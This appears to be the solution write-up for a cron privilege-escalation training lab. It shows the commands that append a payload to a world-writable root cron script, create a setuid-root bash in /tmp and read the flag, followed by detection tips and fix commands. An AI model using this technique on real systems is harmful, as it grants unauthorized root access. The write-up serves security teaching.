# Lab 03 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
# 1. Find the root cron job
cat /etc/cron.d/rucr-lab-backup
# * * * * * root /opt/lab/03-cron-privesc/backup.sh

# 2. The script is world-writable (mode 0777). Append a payload that, running
#    as root, gives us a setuid-root copy of bash.
cat >> /opt/lab/03-cron-privesc/backup.sh <<'EOF'
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
EOF

# 3. Wait up to 60 seconds for cron to run as root, then:
ls -l /tmp/rootbash           # -rwsr-xr-x root root  (SUID root)
/tmp/rootbash -p              # -p keeps the elevated euid
id                            # euid=0(root)
cat /opt/lab/03-cron-privesc/flag.txt
# RUCR{world_writable_cron_runs_as_root}
```

## Why it works

The cron line `... root /opt/.../backup.sh` runs the script **as root**. Because
the script is world-writable, we append commands of our choosing. When cron
fires, root copies `bash` and sets its SUID bit, leaving us a root-owned SUID
shell we can launch at will.

## Detection

- A root cron job writing a SUID binary into `/tmp` is highly anomalous —
  `auditd` watching `/tmp` creation and `chmod`/`setuid` syscalls catches it.
- File-integrity monitoring would flag the changed `backup.sh`.

## Fix

```bash
sudo chmod 755 /opt/lab/03-cron-privesc/backup.sh
sudo rm -f /tmp/rootbash
# Or remove the job entirely:
sudo rm /etc/cron.d/rucr-lab-backup
```
